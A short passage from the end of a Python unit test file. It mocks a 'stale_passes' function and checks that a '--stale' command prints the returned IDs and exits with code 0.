             unittest.mock.patch.object(check, "stale_passes", return_value=[111, 222]), \
             contextlib.redirect_stdout(out):
            rc = check.main(["--stale"])
        self.assertEqual(rc, 0)
        self.assertEqual(out.getvalue().splitlines(), ["111", "222"])

if __name__ == "__main__":
    unittest.main()
